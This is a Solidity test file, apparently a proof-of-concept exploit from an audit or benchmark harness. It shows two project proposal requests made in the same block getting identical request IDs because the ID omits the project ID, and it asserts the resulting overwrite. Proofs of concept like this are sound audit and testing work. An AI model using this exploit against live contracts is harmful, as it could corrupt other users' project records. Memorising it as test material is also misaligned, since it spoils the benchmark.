// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Two distinct projects, same base64RecParam, same block (same block.timestamp).
        // proposalRequest's requestID omits projectId, so the two requests collide.
        bytes32 p1 = bytes32(uint256(0x1111));
        bytes32 p2 = bytes32(uint256(0x2222));
        string memory param = "eyJ0eXBlIjoiREEifQ==";

        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(p1, param, "https://a");
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(p2, param, "https://b");
        vm.stopPrank();

        // Harmful outcome: identical requestID for two different projects.
        assertEq(r1, r2, "requestIDs should collide");
        assertEq(blueprint.totalProposalRequest(), 2, "two requests counted");
        assertEq(blueprint.getLatestProposalRequestID(attacker), r1, "latest overwritten");

        (, bytes32 pr1,) = blueprint.getProjectInfo(p1);
        (, bytes32 pr2,) = blueprint.getProjectInfo(p2);
        assertEq(pr1, r1, "project1 requestID");
        assertEq(pr2, r1, "project2 shares the same requestID");
    }
}
